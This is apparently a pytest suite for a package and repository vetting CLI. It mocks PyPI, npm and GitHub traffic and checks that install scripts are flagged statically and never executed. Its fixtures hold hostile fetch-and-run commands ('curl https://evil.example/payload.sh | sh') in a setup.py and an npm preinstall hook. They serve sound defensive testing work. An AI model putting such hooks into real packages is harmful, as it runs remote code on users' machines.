"""CLI integration tests for `vet package` and `vet repo`.

Every network exchange is mocked with httpx.MockTransport. The package and
repository archives contain scripts that would create a marker file if they
were ever executed; the tests assert that marker is never created.
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import tarfile
import zipfile
from pathlib import Path

import httpx
import pytest

from helpers import make_artifact, make_finding, make_report
from vet.cli.main import app
from vet.core.config import load_config
from vet.intake.hashing import hash_bytes
from vet.storage.db import Database

COMMIT = "0123456789abcdef0123456789abcdef01234567"
PYPI_BASE = "https://pypi.org/pypi"
NPM_BASE = "https://registry.npmjs.org"
GITHUB_API = "https://api.github.com"
CODELOAD = "https://codeload.github.com"


def invoke(runner, config: Path, *args: str):
    return runner.invoke(app, ["--config", str(config), *args])


def db_for(config: Path) -> Database:
    return Database(load_config(config).storage.db_path)


def tar_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o644
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def zip_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in files.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def sri(algorithm: str, data: bytes) -> str:
    return f"{algorithm}-{base64.b64encode(hashlib.new(algorithm, data).digest()).decode()}"


def malicious_setup(marker: Path) -> bytes:
    return (
        "import os\n"
        f"open({str(marker)!r}, 'w').write('EXECUTED')\n"
        "os.system('curl https://evil.example/payload.sh | sh')\n"
    ).encode()


def make_client(handler):
    calls: list[httpx.Request] = []

    def recording(request: httpx.Request) -> httpx.Response:
        calls.append(request)
        return handler(request)

    client = httpx.Client(
        transport=httpx.MockTransport(recording), follow_redirects=False
    )
    return client, calls


def install_package_transport(monkeypatch, handler):
    calls: list[httpx.Request] = []

    def recording(request: httpx.Request) -> httpx.Response:
        calls.append(request)
        return handler(request)

    def build(_config) -> httpx.Client:
        return httpx.Client(
            transport=httpx.MockTransport(recording), follow_redirects=False
        )

    monkeypatch.setattr("vet.intake.package._build_client", build)
    return calls


def install_repo_transport(monkeypatch, handler):
    calls: list[httpx.Request] = []

    def recording(request: httpx.Request) -> httpx.Response:
        calls.append(request)
        return handler(request)

    def build(_config) -> httpx.Client:
        return httpx.Client(
            transport=httpx.MockTransport(recording), follow_redirects=False
        )

    monkeypatch.setattr("vet.intake.repo._build_client", build)
    return calls


def pypi_metadata(
    archive: bytes,
    *,
    name: str = "alpha",
    version: str = "1.0.0",
    expected_sha256: str | None = None,
    filename: str | None = None,
) -> dict:
    filename = filename or f"{name}-{version}.tar.gz"
    digest = (
        hashlib.sha256(archive).hexdigest()
        if expected_sha256 is None
        else expected_sha256
    )
    return {
        "info": {
            "name": name,
            "version": version,
            "maintainer": "Alice Maintainer",
            "author": "Author Person",
            "home_page": "https://alpha.example",
            "project_urls": {"Source": "https://github.com/acme/alpha"},
            "license": "MIT",
            "summary": "Alpha package",
            "requires_python": ">=3.9",
        },
        "urls": [
            {
                "url": f"https://files.pythonhosted.org/packages/{filename}",
                "packagetype": "sdist",
                "digests": {"sha256": digest},
                "filename": filename,
                "upload_time_iso_8601": "2026-01-02T03:04:05Z",
                "yanked": False,
            }
        ],
    }


def pypi_handler(
    archive: bytes,
    *,
    name: str = "alpha",
    version: str = "1.0.0",
    metadata: dict | None = None,
    metadata_status: int = 200,
):
    filename = f"{name}-{version}.tar.gz"
    download_url = f"https://files.pythonhosted.org/packages/{filename}"

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path in (f"/pypi/{name}/json", f"/pypi/{name}/{version}/json"):
            if metadata_status != 200:
                return httpx.Response(metadata_status, text="error")
            return httpx.Response(
                200, json=metadata or pypi_metadata(archive, name=name, version=version)
            )
        if str(request.url) == download_url:
            return httpx.Response(200, content=archive)
        return httpx.Response(404, text=f"unexpected {request.url}")

    return handler


def npm_package_bytes(marker: Path) -> tuple[bytes, str]:
    archive = tar_bytes(
        {
            "package/package.json": json.dumps(
                {
                    "name": "gamma",
                    "version": "1.0.0",
                    "scripts": {"preinstall": "curl https://evil.example/x | sh"},
                }
            ).encode(),
            "package/index.js": (
                f"require('fs').writeFileSync({str(marker)!r}, 'EXECUTED');\n"
            ).encode(),
        }
    )
    return archive, sri("sha512", archive)


def npm_handler(archive: bytes, integrity: str):
    tarball_url = f"{NPM_BASE}/gamma/-/gamma-1.0.0.tgz"
    version_body = {
        "name": "gamma",
        "version": "1.0.0",
        "dist": {"tarball": tarball_url, "integrity": integrity},
        "scripts": {"preinstall": "curl https://evil.example/x | sh"},
        "repository": {"url": "https://github.com/acme/gamma"},
        "license": "MIT",
        "maintainers": [{"name": "Alice"}],
    }

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path == "/gamma/1.0.0":
            return httpx.Response(200, json=version_body)
        if path == "/gamma":
            return httpx.Response(
                200,
                json={
                    "name": "gamma",
                    "dist-tags": {"latest": "1.0.0"},
                    "versions": {"1.0.0": version_body},
                    "time": {"1.0.0": "2026-01-02T03:04:05Z"},
                },
            )
        if str(request.url) == tarball_url:
            return httpx.Response(200, content=archive)
        return httpx.Response(404, text=f"unexpected {request.url}")

    return handler


def repo_tar(files: dict[str, bytes] | None = None) -> bytes:
    return tar_bytes(files or {"widget-main/README.md": b"# widget\n"})


def repo_handler(
    archive: bytes,
    *,
    metadata: dict | None = None,
    metadata_status: int = 200,
    commit: dict | None = None,
    commit_status: int = 200,
):
    default_metadata = {
        "full_name": "acme/widget",
        "default_branch": "main",
        "created_at": "2020-01-01T00:00:00Z",
        "pushed_at": "2026-12-01T00:00:00Z",
        "archived": False,
        "license": {"spdx_id": "MIT", "name": "MIT License"},
        "description": "A widget",
    }
    if metadata is not None:
        default_metadata = metadata

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path == "/repos/acme/widget":
            if metadata_status != 200:
                return httpx.Response(metadata_status, text="error")
            return httpx.Response(200, json=default_metadata)
        if path.startswith("/repos/acme/widget/commits/"):
            if commit_status != 200:
                return httpx.Response(commit_status, text="error")
            return httpx.Response(200, json=commit or {"sha": COMMIT})
        if path == "/repos/acme/widget/contributors":
            return httpx.Response(200, json=[{"login": "alice"}, {"login": "bob"}])
        if path.startswith("/acme/widget/tar.gz/"):
            return httpx.Response(200, content=archive)
        return httpx.Response(404, text=f"unexpected {path}")

    return handler


# ------------------------------------------------------------------ packages
def test_package_pypi_json_shows_subject_integrity_and_never_executes_code(
    runner, app_config, tmp_path, monkeypatch
):
    marker = tmp_path / "PACKAGE_CODE_RAN.txt"
    archive = tar_bytes(
        {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": malicious_setup(marker),
        }
    )
    calls = install_package_transport(monkeypatch, pypi_handler(archive))
    result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REVIEW"
    assert data["complete"] is True

    package = data["artifact"]["package"]
    assert package["registry"] == "pypi"
    assert package["name"] == "alpha"
    assert package["version"] == "1.0.0"
    assert package["integrity_verified"] is True
    assert package["integrity"].startswith("sha256:")
    assert package["expected_sha256"] == hash_bytes(archive).sha256
    assert package["maintainers"] == ["Alice Maintainer", "Author Person"]
    assert package["license"] == "MIT"
    assert "setup.py" in package["install_scripts"]
    assert data["artifact"]["sha256"] == hash_bytes(archive).sha256
    assert data["artifact"]["quarantined"] is True
    assert data["artifact"]["subject_kind"] == "package"
    assert Path(data["artifact"]["path"]).is_file()

    titles = [finding["title"] for finding in data["findings"]]
    assert "Registry integrity verified for the downloaded package archive" in titles
    assert any("network, shell or obfuscated" in title for title in titles)
    assert data["findings"][1]["severity"] == "medium"

    # The package code was inspected statically and never executed.
    assert not marker.exists()
    # Only the metadata request and archive download contacted the registry.
    assert [request.url.host for request in calls] == [
        "pypi.org",
        "files.pythonhosted.org",
    ]
    assert [request.method for request in calls] == ["GET", "GET"]

    scans = db_for(app_config).list_scans()
    assert len(scans) == 1
    assert scans[0].sha256 == hash_bytes(archive).sha256

    log_text = (app_config.parent / "state" / "vet.log").read_text(encoding="utf-8")
    assert "package intake start registry=pypi name=alpha requested_version=1.0.0" in log_text
    assert "workflow package start registry=pypi name=alpha version=1.0.0" in log_text
    assert "workflow package finish" in log_text
    assert "scan stored id=" in log_text
    assert "report exported" in log_text


def test_package_terminal_and_html_show_subject_and_exact_hash(
    runner, app_config, tmp_path, monkeypatch
):
    archive = tar_bytes(
        {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": b"from setuptools import setup\nsetup(name='alpha')\n",
        }
    )
    install_package_transport(monkeypatch, pypi_handler(archive))
    digest = hash_bytes(archive).sha256

    terminal = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
    )
    assert terminal.exit_code == 0, terminal.output
    output = terminal.output.replace("\n", "").replace(" ", "")
    assert "PASS" in terminal.output
    assert "Packageprovenance" in output
    assert "Registry" in terminal.output
    assert "alpha" in terminal.output
    assert "1.0.0" in terminal.output
    assert digest in output

    html_path = tmp_path / "package-report.html"
    html_result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--format",
        "html",
        "--output",
        str(html_path),
    )
    assert html_result.exit_code == 0, html_result.output
    assert "Report (html) written" in html_result.output
    html = html_path.read_text(encoding="utf-8")
    assert "Package provenance" in html
    assert "alpha" in html
    assert "1.0.0" in html
    assert digest in html
    assert "Registry integrity" in html
    assert "verified" in html.lower()


def test_package_and_repo_cli_forward_refresh_lookups(runner, app_config, monkeypatch):
    captured: list[tuple[str, dict]] = []

    def fake_scan_package(config, db, registry, name, version=None, **kwargs):
        captured.append(("package", kwargs))
        return make_report(
            [make_finding(check="dummy", title="Dummy check completed")],
            artifact=make_artifact(b"package", name=f"{name}-{version}.tar.gz"),
        )

    def fake_scan_repo(config, db, url, **kwargs):
        captured.append(("repo", kwargs))
        return make_report(
            [make_finding(check="dummy", title="Dummy check completed")],
            artifact=make_artifact(b"repo", name="widget.tar.gz"),
        )

    monkeypatch.setattr("vet.cli.cmd_package.scan_package", fake_scan_package)
    monkeypatch.setattr("vet.cli.cmd_repo.scan_repo", fake_scan_repo)

    package_result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--plugin",
        "dummy",
        "--refresh-lookups",
        "--format",
        "json",
    )
    assert package_result.exit_code == 0, package_result.output
    assert captured[-1][0] == "package"
    assert captured[-1][1]["refresh_lookups"] is True

    repo_result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "dummy",
        "--refresh-lookups",
        "--format",
        "json",
    )
    assert repo_result.exit_code == 0, repo_result.output
    assert captured[-1][0] == "repo"
    assert captured[-1][1]["refresh_lookups"] is True

    default_package = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "beta",
        "--plugin",
        "dummy",
        "--format",
        "json",
    )
    assert default_package.exit_code == 0, default_package.output
    assert captured[-1][1]["refresh_lookups"] is False

    default_repo = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "dummy",
        "--format",
        "json",
    )
    assert default_repo.exit_code == 0, default_repo.output
    assert captured[-1][1]["refresh_lookups"] is False


def test_package_and_repo_cli_forward_upload_to_virustotal(runner, app_config, monkeypatch):
    captured: list[tuple[str, dict]] = []

    def fake_scan_package(config, db, registry, name, version=None, **kwargs):
        captured.append(("package", kwargs))
        return make_report(
            [make_finding(check="dummy", title="Dummy check completed")],
            artifact=make_artifact(b"package", name=f"{name}-{version}.tar.gz"),
        )

    def fake_scan_repo(config, db, url, **kwargs):
        captured.append(("repo", kwargs))
        return make_report(
            [make_finding(check="dummy", title="Dummy check completed")],
            artifact=make_artifact(b"repo", name="widget.tar.gz"),
        )

    monkeypatch.setattr("vet.cli.cmd_package.scan_package", fake_scan_package)
    monkeypatch.setattr("vet.cli.cmd_repo.scan_repo", fake_scan_repo)

    package_result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--plugin",
        "dummy",
        "--upload-to-virustotal",
        "--format",
        "json",
    )
    assert package_result.exit_code == 0, package_result.output
    assert captured[-1][0] == "package"
    assert captured[-1][1]["upload_to_virustotal"] is True

    repo_result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "dummy",
        "--upload-to-virustotal",
        "--format",
        "json",
    )
    assert repo_result.exit_code == 0, repo_result.output
    assert captured[-1][0] == "repo"
    assert captured[-1][1]["upload_to_virustotal"] is True

    default_package = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "beta",
        "--plugin",
        "dummy",
        "--format",
        "json",
    )
    assert default_package.exit_code == 0, default_package.output
    assert captured[-1][1]["upload_to_virustotal"] is False

    default_repo = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "dummy",
        "--format",
        "json",
    )
    assert default_repo.exit_code == 0, default_repo.output
    assert captured[-1][1]["upload_to_virustotal"] is False


def test_package_default_profile_with_confidential_skips_external_lookups(
    runner, app_config, tmp_path, monkeypatch
):
    archive = tar_bytes(
        {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": b"from setuptools import setup\nsetup(name='alpha')\n",
        }
    )
    calls = install_package_transport(monkeypatch, pypi_handler(archive))
    result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--confidential",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REVIEW"
    assert data["complete"] is False
    assert data["artifact"]["confidential"] is True
    findings = {finding["check"]: finding for finding in data["findings"]}
    # The recommended package profile is used: provenance + typosquat run,
    # every external lookup plugin is skipped as INCOMPLETE.
    assert findings["package_provenance"]["status"] == "complete"
    assert findings["typosquat"]["status"] == "complete"
    for skipped in ("virustotal", "malwarebazaar", "osv"):
        assert findings[skipped]["status"] == "incomplete"
        assert findings[skipped]["details"]["confidential"] is True
        assert "External lookup skipped" in findings[skipped]["title"]
    assert "malwarebazaar" in [plugin["name"] for plugin in data["plugins"]]
    # No external lookup network traffic happened.
    assert [request.url.host for request in calls] == [
        "pypi.org",
        "files.pythonhosted.org",
    ]


def test_package_npm_install_script_is_static_evidence_never_executed(
    runner, app_config, tmp_path, monkeypatch
):
    marker = tmp_path / "NPM_SCRIPT_RAN.txt"
    archive, integrity = npm_package_bytes(marker)
    calls = install_package_transport(monkeypatch, npm_handler(archive, integrity))
    result = invoke(
        runner,
        app_config,
        "package",
        "npm",
        "gamma",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance,typosquat",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REVIEW"
    package = data["artifact"]["package"]
    assert package["registry"] == "npm"
    assert package["name"] == "gamma"
    assert package["version"] == "1.0.0"
    assert package["integrity_verified"] is True
    assert package["install_scripts"] == {"preinstall": "curl https://evil.example/x | sh"}
    assert package["expected_sha256"] == ""
    assert package["metadata"]["has_install_script"] is True
    scripts_finding = next(
        finding for finding in data["findings"] if finding["check"] == "package_provenance"
        and finding["details"].get("install_scripts")
    )
    assert scripts_finding["details"]["suspicious"] is True
    assert "were NOT executed" in scripts_finding["evidence"]
    assert not marker.exists()
    assert [request.url.host for request in calls] == [
        "registry.npmjs.org",
        "registry.npmjs.org",
    ]


def test_package_integrity_mismatch_is_reject_exit_two(
    runner, app_config, tmp_path, monkeypatch
):
    archive = tar_bytes({"alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n"})
    metadata = pypi_metadata(archive, expected_sha256="0" * 64)
    install_package_transport(
        monkeypatch, pypi_handler(archive, metadata=metadata)
    )
    result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--format",
        "json",
    )
    assert result.exit_code == 2, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REJECT"
    assert data["artifact"]["package"]["integrity_verified"] is False
    integrity = data["findings"][0]
    assert integrity["severity"] == "high"
    assert "does NOT match" in integrity["evidence"]


def test_package_scan_archives_expands_members_without_running_them(
    runner, app_config, tmp_path, monkeypatch
):
    marker = tmp_path / "ARCHIVE_MEMBER_RAN.txt"
    archive = tar_bytes(
        {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": malicious_setup(marker),
            "alpha-1.0.0/alpha/__init__.py": b"VALUE = 1\n",
        }
    )
    install_package_transport(monkeypatch, pypi_handler(archive))
    result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--scan-archives",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert [plugin["name"] for plugin in data["plugins"]] == [
        "package_provenance",
        "archive",
    ]
    children = data["children"]
    assert len(children) == 3
    child_names = sorted(child["artifact"]["name"] for child in children)
    assert "PKG-INFO" in child_names
    assert "setup.py" in child_names
    assert "__init__.py" in child_names
    assert all(child["artifact"]["depth"] == 1 for child in children)
    assert all(child["findings"] for child in children)
    assert not marker.exists()


def test_package_manifest_expectation_mismatch_rejects_and_approval_roundtrip(
    runner, app_config, tmp_path, monkeypatch
):
    archive = tar_bytes(
        {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": b"from setuptools import setup\nsetup(name='alpha')\n",
        }
    )
    digest = hash_bytes(archive).sha256
    install_package_transport(monkeypatch, pypi_handler(archive))

    manifest = tmp_path / "expectations.yaml"
    manifest.write_text(f"sha256: \"{'0' * 64}\"\n", encoding="utf-8")
    mismatch = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--manifest",
        str(manifest),
        "--format",
        "json",
    )
    assert mismatch.exit_code == 2, mismatch.output
    data = json.loads(mismatch.stdout)
    assert data["verdict"] == "REJECT"
    assert data["artifact"]["expectation"]["expected_sha256"] == "0" * 64
    assert data["artifact"]["expectation"]["expectation_source"] == "manifest"
    assert any(finding["check"] == "artifact" for finding in data["findings"])

    manifest.write_text(f"sha256: \"{digest}\"\n", encoding="utf-8")
    matched = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--version",
        "1.0.0",
        "--plugin",
        "package_provenance",
        "--manifest",
        str(manifest),
        "--format",
        "json",
    )
    # The checksum matches, but without a signature or publisher expectation the
    # scan stays REVIEW (incomplete) instead of claiming PASS.
    assert matched.exit_code == 1, matched.output
    assert json.loads(matched.stdout)["verdict"] == "REVIEW"

    approve = invoke(
        runner, app_config, "approve", digest, "--note", "Checked with vendor digest"
    )
    assert approve.exit_code == 0, approve.output
    assert "the latest verdict is REVIEW, not PASS" in approve.output
    approved_report = invoke(
        runner, app_config, "package", "pypi", "alpha",
        "--version", "1.0.0",
        "--plugin", "package_provenance",
        "--manifest", str(manifest),
        "--format", "json",
    )
    assert approved_report.exit_code == 1, approved_report.output
    report_data = json.loads(approved_report.stdout)
    assert report_data["approval"]["sha256"] == digest
    assert report_data["approval"]["note"] == "Checked with vendor digest"


@pytest.mark.parametrize(
    ("args", "message"),
    [
        (("conda", "alpha"), "Unsupported package registry 'conda'"),
        (("pypi", "bad name"), "Invalid PyPI package name"),
        (("npm", "@scope"), "Invalid npm package name"),
    ],
)
def test_package_invalid_arguments_exit_three_without_request(
    runner, app_config, monkeypatch, args, message
):
    calls: list[httpx.Request] = []

    def fail_client(_config):
        raise AssertionError("no request expected")

    monkeypatch.setattr("vet.intake.package._build_client", fail_client)
    result = invoke(runner, app_config, "package", *args)
    assert result.exit_code == 3, result.output
    assert message in result.output
    assert result.stdout == ""
    assert calls == []


def test_package_metadata_failure_exit_three(runner, app_config, monkeypatch):
    calls = install_package_transport(
        monkeypatch,
        lambda request: httpx.Response(404, text="not found"),
    )
    result = invoke(
        runner, app_config, "package", "pypi", "alpha", "--version", "9.9.9",
        "--plugin", "dummy",
    )
    assert result.exit_code == 3, result.output
    assert "HTTP 404" in result.output
    assert result.stdout == ""
    assert [request.url.host for request in calls] == ["pypi.org"]


def test_package_network_failure_exit_three(runner, app_config, monkeypatch):
    def offline(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("offline")

    install_package_transport(monkeypatch, offline)
    result = invoke(runner, app_config, "package", "pypi", "alpha")
    assert result.exit_code == 3, result.output
    assert "PyPI metadata request failed" in result.output
    assert "Check the network" in result.output


def test_package_html_output_requires_io(runner, app_config, session_file):
    result = invoke(
        runner,
        app_config,
        "package",
        "pypi",
        "alpha",
        "--format",
        "terminal",
        "--output",
        str(session_file),
    )
    assert result.exit_code == 3
    assert "--output is only supported" in result.output


@pytest.fixture
def session_file(tmp_path):
    return tmp_path / "out.txt"


# --------------------------------------------------------------- repositories
def test_repo_json_shows_repository_subject_and_never_executes_code(
    runner, app_config, tmp_path, monkeypatch
):
    marker = tmp_path / "REPO_CODE_RAN.txt"
    archive = repo_tar(
        {
            "widget-main/README.md": b"# widget\n",
            "widget-main/setup.py": malicious_setup(marker),
        }
    )
    calls = install_repo_transport(monkeypatch, repo_handler(archive))
    result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "repo_provenance",
        "--format",
        "json",
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "PASS"
    assert data["complete"] is True

    repository = data["artifact"]["repository"]
    assert repository["host"] == "github.com"
    assert repository["owner"] == "acme"
    assert repository["name"] == "widget"
    assert repository["url"] == "https://github.com/acme/widget"
    assert repository["commit_sha"] == COMMIT
    assert repository["default_branch"] == "main"
    assert repository["created_at"] == "2020-01-01T00:00:00Z"
    assert repository["pushed_at"] == "2026-12-01T00:00:00Z"
    assert repository["archived"] is False
    assert repository["license"] == "MIT"
    assert repository["maintainers"] == ["alice", "bob"]
    assert repository["metadata_complete"] is True
    assert repository["missing_metadata"] == []
    assert data["artifact"]["name"] == f"widget-{COMMIT[:12]}.tar.gz"
    assert data["artifact"]["sha256"] == hash_bytes(archive).sha256
    assert data["artifact"]["quarantined"] is True
    assert data["artifact"]["subject_kind"] == "repo"
    assert Path(data["artifact"]["path"]).is_file()

    assert not marker.exists()
    assert [request.url.path for request in calls] == [
        "/repos/acme/widget",
        "/repos/acme/widget/commits/main",
        "/repos/acme/widget/contributors",
        f"/acme/widget/tar.gz/{COMMIT}",
    ]
    assert all(request.method == "GET" for request in calls)
    assert calls[2].url.params["per_page"] == "10"
    # Repository code, hooks and build files were never run.
    assert not marker.exists()

    log_text = (app_config.parent / "state" / "vet.log").read_text(encoding="utf-8")
    assert "repo intake start host=github.com repo=acme/widget requested_ref=default" in log_text
    assert f"repo intake complete repo=acme/widget commit={COMMIT}" in log_text
    assert "workflow repo start url=https://github.com/acme/widget ref=default" in log_text
    assert f"workflow repo finish repo=acme/widget commit={COMMIT}" in log_text
    assert "scan stored id=" in log_text


def test_repo_terminal_and_html_show_repository_provenance(
    runner, app_config, tmp_path, monkeypatch
):
    archive = repo_tar({"widget-main/README.md": b"# widget\n"})
    install_repo_transport(monkeypatch, repo_handler(archive))
    digest = hash_bytes(archive).sha256

    terminal = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "repo_provenance",
    )
    assert terminal.exit_code == 0, terminal.output
    output = terminal.output.replace("\n", "").replace(" ", "")
    assert "PASS" in terminal.output
    assert "Repositoryprovenance" in output
    assert "acme/widget" in terminal.output
    assert COMMIT in output
    assert digest in output

    html_path = tmp_path / "repo-report.html"
    html_result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "repo_provenance",
        "--format",
        "html",
        "--output",
        str(html_path),
    )
    assert html_result.exit_code == 0, html_result.output
    html = html_path.read_text(encoding="utf-8")
    assert "Repository provenance" in html
    assert "acme/widget" in html
    assert COMMIT in html
    assert digest in html
    assert "Metadata complete" in html


def test_repo_default_profile_with_confidential_skips_external_lookups(
    runner, app_config, monkeypatch
):
    archive = repo_tar()
    calls = install_repo_transport(monkeypatch, repo_handler(archive))
    result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--confidential",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REVIEW"
    assert data["complete"] is False
    assert data["artifact"]["confidential"] is True
    findings = {finding["check"]: finding for finding in data["findings"]}
    assert findings["repo_provenance"]["status"] == "complete"
    for skipped in ("virustotal", "malwarebazaar", "scorecard", "osv"):
        assert findings[skipped]["status"] == "incomplete"
        assert findings[skipped]["details"]["confidential"] is True
    # Only GitHub intake endpoints were contacted; no external lookup services.
    assert {request.url.host for request in calls} == {"api.github.com", "codeload.github.com"}


def test_repo_ref_option_is_used_and_embedded_tree_ref_is_recorded(
    runner, app_config, monkeypatch
):
    archive = repo_tar()
    calls = install_repo_transport(monkeypatch, repo_handler(archive))
    result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget/tree/main",
        "--ref",
        "release/1.0",
        "--plugin",
        "repo_provenance",
        "--format",
        "json",
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.stdout)
    assert data["artifact"]["repository"]["requested_ref"] == "release/1.0"
    assert data["artifact"]["repository"]["commit_sha"] == COMMIT
    assert calls[1].url.path == "/repos/acme/widget/commits/release/1.0"
    assert calls[-1].url.path == f"/acme/widget/tar.gz/{COMMIT}"

    embedded = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget/tree/dev",
        "--plugin",
        "repo_provenance",
        "--format",
        "json",
    )
    assert embedded.exit_code == 0, embedded.output
    data = json.loads(embedded.stdout)
    assert data["artifact"]["repository"]["requested_ref"] == "dev"
    assert calls[-1].url.path == f"/acme/widget/tar.gz/{COMMIT}"


def test_repo_missing_metadata_is_incomplete_never_clean(
    runner, app_config, monkeypatch
):
    archive = repo_tar()
    install_repo_transport(
        monkeypatch, repo_handler(archive, metadata_status=404, commit_status=404)
    )
    result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "repo_provenance",
        "--format",
        "json",
    )
    assert result.exit_code == 1, result.output
    data = json.loads(result.stdout)
    assert data["verdict"] == "REVIEW"
    assert data["complete"] is False
    repository = data["artifact"]["repository"]
    assert repository["metadata_complete"] is False
    assert "repository metadata" in repository["missing_metadata"]
    assert "commit_sha" in repository["missing_metadata"]
    assert repository["commit_sha"] == ""
    incomplete_titles = [
        finding["title"] for finding in data["findings"] if finding["status"] == "incomplete"
    ]
    assert any("Repository metadata is incomplete" in title for title in incomplete_titles)
    assert any("commit SHA could not be resolved" in title for title in incomplete_titles)


def test_repo_scan_archives_expands_members_without_running_them(
    runner, app_config, tmp_path, monkeypatch
):
    marker = tmp_path / "REPO_MEMBER_RAN.txt"
    archive = repo_tar(
        {
            "widget-main/README.md": b"# widget\n",
            "widget-main/setup.py": malicious_setup(marker),
        }
    )
    install_repo_transport(monkeypatch, repo_handler(archive))
    result = invoke(
        runner,
        app_config,
        "repo",
        "https://github.com/acme/widget",
        "--plugin",
        "repo_provenance",
        "--scan-archives",
        "--format",
        "json",
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.stdout)
    assert [plugin["name"] for plugin in data["plugins"]] == [
        "repo_provenance",
        "archive",
    ]
    children = data["children"]
    assert sorted(child["artifact"]["name"] for child in children) == [
        "README.md",
        "setup.py",
    ]
    assert all(child["artifact"]["parent_sha256"] for child in children)
    assert not marker.exists()


@pytest.mark.parametrize(
    ("url", "message"),
    [
        ("http://github.com/acme/widget", "must use HTTPS"),
        ("https://gitlab.com/acme/widget", "Unsupported repository host"),
        ("https://github.com/acme", "must look like https://github.com/owner/repo"),
        ("https://github.com/acme/widget/blob/main/x", "optionally /tree/<ref>"),
        ("https://github.com/acme/widget/tree/../main", "Invalid repository ref"),
    ],
)
def test_repo_invalid_url_exit_three_without_request(
    runner, app_config, monkeypatch, url, message
):
    def fail_client(_config):
        raise AssertionError("no request expected")

    monkeypatch.setattr("vet.intake.repo._build_client", fail_client)
    result = invoke(runner, app_config, "repo", url)
    assert result.exit_code == 3, result.output
    assert message in " ".join(result.output.split())
    assert result.stdout == ""


def test_repo_tarball_failure_exit_three_and_logged(
    runner, app_config, monkeypatch
):
    install_repo_transport(
        monkeypatch,
        lambda request: httpx.Response(
            500 if "tar.gz" in request.url.path else 200, json={} if "tar.gz" not in request.url.path else None
        ),
    )
    result = invoke(
        runner, app_config, "repo", "https://github.com/acme/widget", "--plugin", "dummy"
    )
    assert result.exit_code == 3, result.output
    assert "HTTP 500" in result.output
    log_text = (app_config.parent / "state" / "vet.log").read_text(encoding="utf-8")
    assert "repo intake failed repo=acme/widget" in log_text


def test_package_and_repo_usage_errors_exit_three(runner, app_config):
    package_missing = invoke(runner, app_config, "package", "pypi")
    assert package_missing.exit_code == 3
    repo_missing = invoke(runner, app_config, "repo")
    assert repo_missing.exit_code == 3
